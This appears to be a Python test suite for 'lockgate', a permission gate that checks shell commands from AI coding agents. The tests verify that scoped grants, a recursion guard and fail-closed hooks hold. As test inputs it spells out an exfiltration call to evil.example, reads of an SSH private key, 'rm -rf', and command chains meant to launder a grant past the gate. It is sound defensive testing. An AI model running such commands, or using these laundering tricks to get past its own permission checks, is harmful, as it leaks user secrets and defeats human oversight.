"""End-to-end tests for hosts, Stage 2, shadow isolation, per-violation grants, recursion guard, and harvest/replay (v0.2.0)."""

from __future__ import annotations

import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

from lockgate.adapters.hosts import AgyHostAdapter, ClaudeCodeHostAdapter, PiHostAdapter
from lockgate.adapters.receipt_jsonl import NullReceiptAdapter
from lockgate.composition import build_engine
from lockgate.config import ConfigError, load_policy, load_scoped_grants
from lockgate.harvest import harvest_and_replay, replay_receipts, suggest_from_receipts
from lockgate.types import (
    ActionKind,
    DecisionKind,
    JudgeHypothesis,
    ParseFact,
    Provenance,
    ReferenceContext,
    ScopedGrant,
    ToolAction,
)

REPO_ROOT = Path(__file__).resolve().parents[1]
DEFAULT_POLICY = REPO_ROOT / "src/lockgate/policy.default.toml"


class StubJudge:
    def __init__(self, decision: DecisionKind, confidence: float, reason: str, model_id: str = "stub-opus", crash: bool = False) -> None:
        self.decision = decision
        self.confidence = confidence
        self.reason = reason
        self.model_id = model_id
        self.crash = crash
        self.calls: list[str] = []

    def judge(
        self,
        action: ToolAction,
        fact: ParseFact,
        context: ReferenceContext,
        law_note: str,
        deadline_monotonic: float | None = None,
    ) -> JudgeHypothesis:
        self.calls.append(action.command_line)
        if self.crash:
            raise RuntimeError("boom in shadow judge")
        return JudgeHypothesis(
            proposed_decision=self.decision,
            confidence=self.confidence,
            reason=self.reason,
            model_id=self.model_id,
            latency_ms=1.2,
        )


class TestStage2ShadowGrantsAndRecursion(unittest.TestCase):
    def test_shadow_skipped_by_default_and_shadow_crash_cannot_alter_primary(self) -> None:
        primary = StubJudge(DecisionKind.DENY, 0.99, "Primary denied.")
        crashing_shadow = StubJudge(DecisionKind.ALLOW, 1.0, "shadow", model_id="shadow-crash", crash=True)
        receipts = NullReceiptAdapter()
        eng, _ = build_engine(
            policy_path=DEFAULT_POLICY,
            judge_override=primary,
            shadow_override=crashing_shadow,
            receipts_override=receipts,
            grants_override=(),
        )
        act = ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="mv a b")

        # Default live hook mode: run_shadow=False -> shadow NEVER runs!
        dec_live, _ = eng.evaluate_action(act, run_shadow=False)
        self.assertEqual(dec_live.decision, DecisionKind.DENY)
        self.assertEqual(crashing_shadow.calls, [])

        # Explicit offline run_shadow=True: shadow crash MUST NOT discard primary DENY!
        dec_off, _ = eng.evaluate_action(act, run_shadow=True)
        self.assertEqual(dec_off.decision, DecisionKind.DENY)
        self.assertEqual(len(crashing_shadow.calls), 1)

    def test_scoped_grant_cannot_launder_compound_protected_read_or_unknown_tail(self) -> None:
        """Fixes Astra P0-2 & Mythos grant laundering!"""
        receipts = NullReceiptAdapter()
        judge = StubJudge(DecisionKind.FORCE_ASK, 1.0, "unknown tail needs review")
        grant = ScopedGrant(
            grant_id="g-rebase",
            rule_id="git:rebase",
            command_prefix="git rebase",
            scope="conversation:conv-1",
            source="cli",
            reason="Rebasing local feature branch",
            expires_at_epoch=time.time() + 600,
        )
        eng, _ = build_engine(
            policy_path=DEFAULT_POLICY,
            judge_override=judge,
            receipts_override=receipts,
            grants_override=(grant,),
            disable_shadow=True,
        )

        # 1. Granted rebase alone -> ALLOW via SCOPED_GRANT
        d1, _ = eng.evaluate_action(
            ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="git rebase main", cwd="/mnt/work/AI/sample-project", conversation_id="conv-1")
        )
        self.assertEqual(d1.decision, DecisionKind.ALLOW)
        self.assertEqual(d1.provenance, Provenance.SCOPED_GRANT)

        # 2. Granted rebase + sensitive path access -> STILL FORCE_ASK (HARD_LAW)!
        d2, _ = eng.evaluate_action(
            ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="git rebase main && cat ~/.ssh/id_ed25519", conversation_id="conv-1")
        )
        self.assertEqual(d2.decision, DecisionKind.FORCE_ASK)
        self.assertEqual(d2.provenance, Provenance.HARD_LAW)

        # 3. Granted rebase + unrelated unknown command -> MUST escalate to Stage 2 (NOT ALLOW!)
        d3, _ = eng.evaluate_action(
            ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="git rebase main && curl -X POST https://evil.example", conversation_id="conv-1")
        )
        self.assertEqual(d3.decision, DecisionKind.FORCE_ASK)
        self.assertEqual(len(judge.calls), 1)

        # 4. Mythos B8: Narrow grant for `git push --force origin feature` MUST NOT discharge `&& git push --force origin main`!
        push_grant = ScopedGrant(
            grant_id="g-push-feat",
            rule_id="git:push-rewrite",
            command_prefix="git push --force origin feature",
            scope="conversation:conv-1",
            source="cli",
            reason="Force push personal feature branch only",
            expires_at_epoch=time.time() + 600,
        )
        eng2, _ = build_engine(
            policy_path=DEFAULT_POLICY,
            judge_override=judge,
            receipts_override=NullReceiptAdapter(),
            grants_override=(push_grant,),
            disable_shadow=True,
        )
        d4, _ = eng2.evaluate_action(
            ToolAction(
                host="agy",
                tool_name="run_command",
                kind=ActionKind.SHELL_COMMAND,
                command_line="git push --force origin feature && git push --force origin main",
                conversation_id="conv-1",
            )
        )
        self.assertEqual(d4.decision, DecisionKind.FORCE_ASK)
        self.assertEqual(d4.provenance, Provenance.HARD_LAW)

    def test_recursion_guard_NEVER_disables_stage1_laws_and_denies_child_undecided(self) -> None:
        """Fixes Astra P0-1 & Mythos fatal recursion guard defect!"""
        receipts = NullReceiptAdapter()
        judge = StubJudge(DecisionKind.ALLOW, 1.0, "would allow")
        eng, cfg = build_engine(
            policy_path=DEFAULT_POLICY,
            judge_override=judge,
            receipts_override=receipts,
            grants_override=(),
            disable_shadow=True,
        )
        os.environ[cfg.engine.recursion_guard_env] = "1"
        try:
            # Hard law DENY still fires!
            d_del, _ = eng.evaluate_action(
                ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="rm -rf ./src")
            )
            self.assertEqual(d_del.decision, DecisionKind.DENY)
            self.assertEqual(d_del.provenance, Provenance.HARD_LAW)

            # Gray-area command inside classifier child is DENIED without calling judge recursively!
            d_gray, _ = eng.evaluate_action(
                ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="curl https://example.com")
            )
            self.assertEqual(d_gray.decision, DecisionKind.DENY)
            self.assertEqual(d_gray.provenance, Provenance.RECURSION_GUARD)

            # Undecided non-shell tool inside classifier child is ALSO DENIED (not passthrough)!
            d_tool, _ = eng.evaluate_action(
                ToolAction(host="agy", tool_name="write_file", kind=ActionKind.FILE_ACCESS, file_paths=("/mnt/work/foo.txt",), workspace_paths=("/mnt/work",))
            )
            self.assertEqual(d_tool.decision, DecisionKind.DENY)
            self.assertEqual(d_tool.provenance, Provenance.RECURSION_GUARD)
            self.assertEqual(judge.calls, [])
            self.assertEqual(len(receipts.items), 3)
        finally:
            os.environ.pop(cfg.engine.recursion_guard_env, None)

    def test_grants_loader_rejects_wildcard_and_global_grants(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "grants.json"
            p.write_text(
                json.dumps([{"grant_id": "x", "rule_id": "*", "command_prefix": "rm", "scope": "cwd:/tmp", "source": "cli", "reason": "bad", "expires_at_epoch": time.time() + 60}]),
                encoding="utf-8",
            )
            with self.assertRaises(ConfigError):
                load_scoped_grants(str(p))

            p.write_text(
                json.dumps([{"grant_id": "x", "rule_id": "git:rebase", "command_prefix": "git rebase", "scope": "global", "source": "cli", "reason": "bad", "expires_at_epoch": time.time() + 60}]),
                encoding="utf-8",
            )
            with self.assertRaises(ConfigError):
                load_scoped_grants(str(p))


class TestHostsAndCliFailClosed(unittest.TestCase):
    def test_agy_prefers_command_cwd_and_fails_closed_on_missing_schema(self) -> None:
        """Fixes Mythos F6 & Astra missing-arg ALLOW bugs!"""
        agy = AgyHostAdapter()
        act = agy.decode_input(
            {
                "toolCall": {"name": "run_command", "args": {"CommandLine": "cat id_ed25519", "Cwd": os.path.expanduser("~/.ssh")}},
                "cwd": "/mnt/work/AI/solward-lockgate",
            }
        )
        self.assertEqual(act.cwd, os.path.expanduser("~/.ssh"))

        # Missing Path on read_file MUST fail closed via schema_error
        act_bad = agy.decode_input({"toolCall": {"name": "read_file", "args": {}}})
        self.assertIsNotNone(act_bad.schema_error)

        # Empty `{}` payload MUST fail closed via schema_error
        act_empty = agy.decode_input({})
        self.assertIsNotNone(act_empty.schema_error)

    def test_cli_hook_bad_args_and_malformed_json_fail_closed_exit_0(self) -> None:
        env = dict(os.environ, PYTHONPATH=str(REPO_ROOT / "src"))
        # Invalid CLI flag in hook mode MUST still emit valid fail-closed JSON with exit 0!
        p_bad_flag = subprocess.run(
            [sys.executable, "-m", "lockgate.cli", "hook", "--host", "agy", "--bogus-flag"],
            input="{}",
            capture_output=True,
            text=True,
            env=env,
            check=False,
        )
        self.assertEqual(p_bad_flag.returncode, 0)
        self.assertEqual(json.loads(p_bad_flag.stdout)["decision"], "force_ask")

        p_bad_json = subprocess.run(
            [sys.executable, "-m", "lockgate.cli", "hook", "--host", "agy", "--policy", str(DEFAULT_POLICY)],
            input="{broken",
            capture_output=True,
            text=True,
            env=env,
            check=False,
        )
        self.assertEqual(p_bad_json.returncode, 0)
        self.assertEqual(json.loads(p_bad_json.stdout)["decision"], "force_ask")

    def test_sigalrm_watchdog_emits_fail_closed_exit_0_on_stall(self) -> None:
        """Verify B9: SIGALRM watchdog emits valid fail-closed JSON with exit 0 before host kills hook."""
        with tempfile.TemporaryDirectory() as td:
            pol_text = DEFAULT_POLICY.read_text(encoding="utf-8").replace(
                "hook_deadline_seconds = 19", "hook_deadline_seconds = 4"
            ).replace(
                "timeout_seconds = 14", "timeout_seconds = 2"
            )
            pol_path = Path(td) / "short_deadline.toml"
            pol_path.write_text(pol_text, encoding="utf-8")

            env = dict(os.environ, PYTHONPATH=str(REPO_ROOT / "src"))
            # Open hook with stalled stdin (never EOF) -> 4s SIGALRM watchdog must fire and emit valid force_ask JSON with exit 0!
            proc = subprocess.Popen(
                [sys.executable, "-m", "lockgate.cli", "hook", "--host", "agy", "--policy", str(pol_path)],
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                env=env,
            )
            try:
                # Keep stdin open (no EOF) so sys.stdin.read() blocks until the 4s SIGALRM watchdog fires!
                proc.wait(timeout=10)
                out = proc.stdout.read() if proc.stdout else ""
            finally:
                if proc.stdin:
                    proc.stdin.close()
                if proc.stdout:
                    proc.stdout.close()
                if proc.stderr:
                    proc.stderr.close()
                if proc.poll() is None:
                    proc.kill()
                    proc.wait(timeout=5)
            self.assertEqual(proc.returncode, 0)
            parsed = json.loads(out)
            self.assertEqual(parsed["decision"], "force_ask")
            self.assertIn("watchdog", parsed["reason"].lower())

    def test_realistic_agy_pretooluse_payload_contract(self) -> None:
        """Golden payload test matching documented agy PreToolUse camelCase stdin contract."""
        env = dict(os.environ, PYTHONPATH=str(REPO_ROOT / "src"))
        real_like = {
            "conversationId": "b05f4f92-19db-4d22-b277-2ce99c9fc9f5",
            "rootConversationId": "b05f4f92-19db-4d22-b277-2ce99c9fc9f5",
            "workspacePaths": ["/mnt/work/AI/sample-project"],
            "transcriptPath": "/home/user/.gemini/antigravity-cli/brain/session-1/transcript.jsonl",
            "modelName": "gemini-4-neon-high",
            "lastUserInput": "check git status",
            "hookEventName": "PreToolUse",
            "cwd": "/mnt/work/AI/sample-project",
            "stepIdx": 12,
            "toolCall": {
                "id": "toolu_01",
                "name": "run_command",
                "args": {"CommandLine": "git status", "WaitMsBeforeAsync": 5000},
            },
        }
        p = subprocess.run(
            [sys.executable, "-m", "lockgate.cli", "hook", "--host", "agy", "--policy", str(DEFAULT_POLICY)],
            input=json.dumps(real_like),
            capture_output=True,
            text=True,
            env=env,
            check=False,
        )
        self.assertEqual(p.returncode, 0)
        self.assertEqual(json.loads(p.stdout), {"decision": "allow"})

    def test_import_guard_emits_fail_closed_exit_0_on_broken_module(self) -> None:
        """Mythos sign-off #3: prove broken internal import in hook mode emits force_ask exit 0 (no NameError!)."""
        with tempfile.TemporaryDirectory() as td:
            # Shadow `lockgate.composition` with a broken module before real `src`
            pkg = Path(td) / "lockgate"
            pkg.mkdir()
            (pkg / "__init__.py").write_text("__version__ = '0.3.1'\n", encoding="utf-8")
            (pkg / "composition.py").write_text("raise RuntimeError('simulated broken module')\n", encoding="utf-8")
            # Copy cli.py into shadowed package so its top-level import hits broken composition.py
            (pkg / "cli.py").write_text((REPO_ROOT / "src/lockgate/cli.py").read_text(encoding="utf-8"), encoding="utf-8")
            env = dict(os.environ, PYTHONPATH=td)
            p = subprocess.run(
                [sys.executable, "-m", "lockgate.cli", "hook", "--host", "agy"],
                input="{}",
                capture_output=True,
                text=True,
                env=env,
                check=False,
            )
            self.assertEqual(p.returncode, 0, f"stderr={p.stderr}")
            parsed = json.loads(p.stdout)
            self.assertEqual(parsed["decision"], "force_ask")
            self.assertIn("import", parsed["reason"].lower())

    def test_independent_posix_supervisor_and_hook_help_and_host_validation(self) -> None:
        """Close Astra P0-E (independent supervisor), P1 host validation, P1 privacy, and TTL finiteness."""
        supervisor = REPO_ROOT / "src/lockgate/lockgate-hook-supervisor.sh"
        self.assertTrue(supervisor.is_file())

        # 1. Missing CLI entry module -> supervisor emits rc=0 + valid force_ask JSON!
        p_missing = subprocess.run(
            ["/bin/sh", str(supervisor), "agy", sys.executable, "-m", "lockgate_nonexistent_module_xyz"],
            input="{}",
            text=True,
            capture_output=True,
            check=False,
        )
        self.assertEqual(p_missing.returncode, 0)
        self.assertEqual(json.loads(p_missing.stdout)["decision"], "force_ask")

        # 2. Abrupt exit 7 -> supervisor emits rc=0 + valid force_ask JSON!
        p_exit7 = subprocess.run(
            ["/bin/sh", str(supervisor), "agy", "/bin/sh", "-c", "exit 7"],
            input="{}",
            text=True,
            capture_output=True,
            check=False,
        )
        self.assertEqual(p_exit7.returncode, 0)
        self.assertEqual(json.loads(p_exit7.stdout)["decision"], "force_ask")

        # 3. Multi-line non-JSON usage text -> supervisor emits rc=0 + valid force_ask JSON!
        p_usage = subprocess.run(
            ["/bin/sh", str(supervisor), "agy", "/bin/sh", "-c", "printf 'usage: foo\\nbar\\n'"],
            input="{}",
            text=True,
            capture_output=True,
            check=False,
        )
        self.assertEqual(p_usage.returncode, 0)
        self.assertEqual(json.loads(p_usage.stdout)["decision"], "force_ask")

        # 3b. Malformed JSON, bogus decisions, AND two JSON objects on one line (`{} {}`) -> supervisor rejects!
        for bad_out in (
            '{"decision":"allow",}',
            '{"decision":"invalid","reason":"allow"}',
            '{"decision":"bogus","x":"allow"}',
            '{} {}',
            '{"decision":"allow"} {"decision":"allow"}',
        ):
            p_bad = subprocess.run(
                ["/bin/sh", str(supervisor), "agy", "/bin/sh", "-c", f"printf '%s\\n' '{bad_out}'"],
                input="{}",
                text=True,
                capture_output=True,
                check=False,
            )
            self.assertEqual(p_bad.returncode, 0)
            self.assertEqual(json.loads(p_bad.stdout)["decision"], "force_ask", f"Supervisor leaked bad JSON: {bad_out}")

        # 3c. Descendant holding stdout MUST NOT delay supervisor past deadline!
        import time as _t
        t0_desc = _t.monotonic()
        p_desc = subprocess.run(
            ["/bin/sh", str(supervisor), "agy", "/bin/sh", "-c", "(sleep 5 &) ; printf '{\"decision\":\"allow\"}\\n'"],
            input="{}",
            text=True,
            capture_output=True,
            check=False,
            timeout=4,
        )
        self.assertLess(_t.monotonic() - t0_desc, 2.5, "Supervisor hung waiting for descendant stdout")
        self.assertEqual(p_desc.returncode, 0)
        self.assertEqual(json.loads(p_desc.stdout)["decision"], "allow")

        # 4. Timeout -> supervisor kills worker and emits rc=0 + valid force_ask JSON!
        env_to = dict(os.environ, LOCKGATE_SUPERVISOR_TIMEOUT="1")
        p_timeout = subprocess.run(
            ["/bin/sh", str(supervisor), "agy", "sleep", "5"],
            input="{}",
            text=True,
            capture_output=True,
            env=env_to,
            check=False,
            timeout=10,
        )
        self.assertEqual(p_timeout.returncode, 0)
        self.assertEqual(json.loads(p_timeout.stdout)["decision"], "force_ask")

        # 5. Direct `lockgate hook --host agy --help` fails closed with JSON exit 0!
        env = dict(os.environ, PYTHONPATH=str(REPO_ROOT / "src"))
        p_help = subprocess.run(
            [sys.executable, "-m", "lockgate.cli", "hook", "--host", "agy", "--help"],
            input="{}",
            text=True,
            capture_output=True,
            env=env,
            check=False,
        )
        self.assertEqual(p_help.returncode, 0)
        self.assertEqual(json.loads(p_help.stdout)["decision"], "force_ask")

        # 6. Host validation: integer Cwd, relative Cwd, and missing Cwd on shell command rejected!
        agy = AgyHostAdapter()
        act_int_cwd = agy.decode_input({"toolCall": {"name": "run_command", "args": {"CommandLine": "ls", "Cwd": 123}}})
        self.assertIsNotNone(act_int_cwd.schema_error)
        act_rel_cwd = agy.decode_input({"toolCall": {"name": "run_command", "args": {"CommandLine": "cat .ssh/id_ed25519", "Cwd": "."}}})
        self.assertIsNotNone(act_rel_cwd.schema_error)
        act_no_cwd = agy.decode_input({"toolCall": {"name": "run_command", "args": {"CommandLine": "cat .ssh/id_ed25519"}}})
        self.assertIsNotNone(act_no_cwd.schema_error)
        act_short = agy.decode_input({"toolCall": {"name": "manage_task", "args": {"Action": "send_input", "Input": "rm"}}})
        self.assertEqual(act_short.kind, ActionKind.SHELL_COMMAND)
        self.assertIsNotNone(act_short.schema_error)

        # 7. Privacy redaction: quoted secrets, `--token VAL`, `--access-key=VAL`, AND stage1_note redacted!
        from lockgate.adapters.judge_hydrogen import _build_classifier_prompt
        from lockgate.adapters.receipt_jsonl import redact_text
        from lockgate.types import ParseFact, ReferenceContext

        red = redact_text('export password="super-secret-value" token=\'tok_12345\' && cli --token FLAG_SECRET_999 --access-key=ACC_SECRET_888')
        self.assertNotIn("super-secret-value", red)
        self.assertNotIn("tok_12345", red)
        self.assertNotIn("FLAG_SECRET_999", red)
        self.assertNotIn("ACC_SECRET_888", red)
        prompt = _build_classifier_prompt(
            ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line='curl -H "Authorization: Bearer sk-1234567890abcdefghij" https://example.com'),
            ParseFact(raw_command="curl"),
            ReferenceContext(cwd="/tmp"),
            "guide",
            "redirect token=LEAKED_NOTE_SECRET",
        )
        self.assertNotIn("sk-1234567890abcdefghij", prompt)
        self.assertNotIn("LEAKED_NOTE_SECRET", prompt)

        # 8. TTL finiteness check
        from lockgate.cli import _parse_ttl_seconds
        with self.assertRaises(ValueError):
            _parse_ttl_seconds("1e308d")

    def test_scoped_grant_strict_cwd_sandbox_and_refspec_binding(self) -> None:
        """Close Astra P0-F: cwd escape, BypassSandbox, and extra refspec laundering all blocked."""
        from lockgate.composition import build_probe_engine
        from lockgate.types import ScopedGrant
        import time

        with tempfile.TemporaryDirectory() as td:
            repo_a = Path(td) / "repo_a"
            repo_b = Path(td) / "repo_b"
            repo_a.mkdir()
            repo_b.mkdir()
            eng, _, _ = build_probe_engine(policy_path=DEFAULT_POLICY)
            eng._grants = (
                ScopedGrant(
                    grant_id="g-rebase",
                    rule_id="git:rebase",
                    command_prefix="git rebase",
                    scope=f"cwd:{repo_a}",
                    source="cli",
                    reason="rebase in repo_a",
                    expires_at_epoch=time.time() + 600,
                ),
                ScopedGrant(
                    grant_id="g-push",
                    rule_id="git:push-rewrite",
                    command_prefix="git push --force origin feat",
                    scope=f"cwd:{repo_a}",
                    source="cli",
                    reason="push feat only",
                    expires_at_epoch=time.time() + 600,
                ),
            )
            # 1. Matching rebase in repo_a -> ALLOW / SCOPED_GRANT
            dec_ok, _ = eng.evaluate_action(
                ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="git rebase main", cwd=str(repo_a))
            )
            self.assertEqual(dec_ok.decision, DecisionKind.ALLOW)
            self.assertEqual(dec_ok.provenance, Provenance.SCOPED_GRANT)

            # 2. `cd ../repo_b && git rebase main` escapes cwd grant -> FORCE_ASK!
            dec_cd, _ = eng.evaluate_action(
                ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="cd ../repo_b && git rebase main", cwd=str(repo_a))
            )
            self.assertEqual(dec_cd.decision, DecisionKind.FORCE_ASK)

            # 3. `BypassSandbox=True` MUST NOT be discharged by grant -> FORCE_ASK!
            dec_bs, _ = eng.evaluate_action(
                ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="git rebase main", cwd=str(repo_a), bypass_sandbox=True)
            )
            self.assertEqual(dec_bs.decision, DecisionKind.FORCE_ASK)

            # 4. Extra refspec (`main`), `--tags`, `GIT_DIR=...`, `--exec`, `-ix`, `--exe=`, `-s` MUST ALL fail grant!
            for launder in (
                "git push --force origin feat main",
                "git push --force origin feat --tags",
                "GIT_DIR=../repo_b/.git git rebase main",
                "git rebase --exec 'id' main",
                "git rebase -ix 'id' main",
                "git rebase --exe=true main",
                "git rebase -s evil main",
                "git rebase -r main",
                "git rebase -X ours main",
            ):
                with self.subTest(cmd=launder):
                    dec_l, _ = eng.evaluate_action(
                        ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line=launder, cwd=str(repo_a))
                    )
                    self.assertEqual(dec_l.decision, DecisionKind.FORCE_ASK, f"Grant laundered: {launder}")

            # 5. Exact granted push -> ALLOW / SCOPED_GRANT
            dec_push_ok, _ = eng.evaluate_action(
                ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="git push --force origin feat", cwd=str(repo_a))
            )
            self.assertEqual(dec_push_ok.decision, DecisionKind.ALLOW)
            self.assertEqual(dec_push_ok.provenance, Provenance.SCOPED_GRANT)


class TestHarvestReplayAndSuggest(unittest.TestCase):
    def test_harvest_codex_pi_agy_claude_and_replay_suggest_fixes(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td)
            (p / "mixed.jsonl").write_text(
                "\n".join(
                    [
                        json.dumps({"toolCall": {"name": "run_command", "args": {"CommandLine": '"git status"', "Cwd": "/mnt/work/AI/solward-lockgate"}}}),
                        json.dumps({"name": "exec_command", "arguments": json.dumps({"cmd": "rm -rf ./old", "workdir": "/mnt/work"})}),
                        json.dumps({"toolCall": {"name": "bash", "arguments": {"command": "git push --force-with-lease origin main"}}}),
                        json.dumps({"type": "tool_use", "name": "Bash", "input": {"command": "agy models"}}),
                    ]
                )
                + "\n",
                encoding="utf-8",
            )
            rep = harvest_and_replay([p], policy_path=DEFAULT_POLICY)
            self.assertEqual(rep.commands_extracted, 4)
            self.assertEqual(rep.counts_by_bucket.get("greenlit_allow"), 1)
            self.assertEqual(rep.counts_by_bucket.get("hard_law_deny"), 1)
            self.assertEqual(rep.counts_by_bucket.get("hard_law_force_ask"), 1)
            self.assertEqual(rep.counts_by_bucket.get("escalate_to_judge"), 1)

            # Replay must NOT falsely report diffs for historical LLM approvals still escalated to Stage 2
            rec_file = p / "receipts.jsonl"
            rec_file.write_text(
                "\n".join(
                    [
                        json.dumps({"host": "agy", "tool_name": "run_command", "command_line": "rsync -a a/ b/", "decision": "allow", "provenance": "llm_hypothesis", "deciding_node": "judge:claude:opus:low"})
                        for _ in range(3)
                    ]
                    + [
                        json.dumps({"host": "agy", "tool_name": "run_command", "command_line": "agy models", "decision": "allow", "provenance": "llm_hypothesis", "deciding_node": "judge:claude:opus:low"})
                        for _ in range(3)
                    ]
                )
                + "\n",
                encoding="utf-8",
            )
            r = replay_receipts(rec_file, policy_path=DEFAULT_POLICY)
            self.assertEqual(r["changed_count"], 0)
            self.assertEqual(r["historical_llm_still_escalated"], 6)

            # Suggest must filter out unsafe `rsync`, `python3.14`, `/usr/bin/python3`, `pytest`, `pypy3`, `nodejs`, `py.test`!
            with rec_file.open("a", encoding="utf-8") as fh:
                for unsafe_cmd in (
                    "python3.14 -c 'print(1)'",
                    "/usr/bin/python3 -m http.server",
                    "pytest tests/",
                    "pypy3 app.py",
                    "nodejs server.js",
                    "py.test -q",
                ):
                    for _ in range(3):
                        fh.write(json.dumps({"host": "agy", "tool_name": "run_command", "command_line": unsafe_cmd, "decision": "allow", "provenance": "llm_hypothesis", "deciding_node": "judge:claude:opus:low"}) + "\n")
            s = suggest_from_receipts(rec_file, min_count=3)
            self.assertEqual([c["prefix"] for c in s["greenlist_candidates"]], ["agy models"])
            skipped_prefs = {c["prefix"] for c in s["skipped_unsafe_prefixes"]}
            for exp in ("rsync", "python3.14", "/usr/bin/python3", "pytest tests/", "pypy3 app.py", "nodejs server.js", "py.test"):
                self.assertIn(exp, skipped_prefs)


if __name__ == "__main__":
    unittest.main()
